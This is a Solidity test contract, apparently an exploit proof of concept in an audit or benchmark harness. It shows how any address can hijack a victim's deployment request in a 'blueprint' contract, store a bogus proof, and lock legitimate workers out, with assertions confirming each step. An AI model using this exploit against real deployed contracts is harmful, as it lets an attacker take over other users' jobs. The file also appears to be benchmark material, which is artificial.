// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L01_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address legitWorker = makeAddr("legitWorker");
    address legitWorker2 = makeAddr("legitWorker2");
    address attacker = makeAddr("attacker");

    function _makeRequest(address who) private returns (bytes32 pid, bytes32 rid) {
        vm.prank(who);
        pid = blueprint.createProjectID();
        vm.prank(who);
        rid = blueprint.createProjectIDAndDeploymentRequest(
            pid, "proposal", "https://server.crestal.network"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // victim creates two deployment requests
        (bytes32 pid1, bytes32 rid1) = _makeRequest(victim);
        (bytes32 pid2, bytes32 rid2) = _makeRequest(victim);

        // probe before: a legitimate worker picks up a fresh request
        vm.prank(legitWorker);
        bool okBefore = blueprint.submitDeploymentRequest(pid1, rid1);
        assertTrue(okBefore, "probe before failed");

        // attack: arbitrary attacker hijacks the fresh request rid2
        vm.prank(attacker);
        bool picked = blueprint.submitDeploymentRequest(pid2, rid2);
        assertTrue(picked, "hijack pickup failed");

        // attacker submits a bogus deployment proof as the "worker"
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid2, rid2, "BOGUS_PROOF_BY_ATTACKER");
        assertEq(
            blueprint.getDeploymentProof(rid2), "BOGUS_PROOF_BY_ATTACKER", "bogus proof not stored"
        );

        // probe after: a different legitimate worker can no longer pick up rid2
        vm.prank(legitWorker2);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.submitDeploymentRequest.selector, pid2, rid2
            )
        );
        assertFalse(okAfter, "fresh worker still able to pick up hijacked request");

        // real worker also cannot submit proof (wrong worker address)
        vm.prank(legitWorker2);
        (bool okProof,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.submitProofOfDeployment.selector, pid2, rid2, "REAL_PROOF"
            )
        );
        assertFalse(okProof, "real worker proof accepted");
    }
}
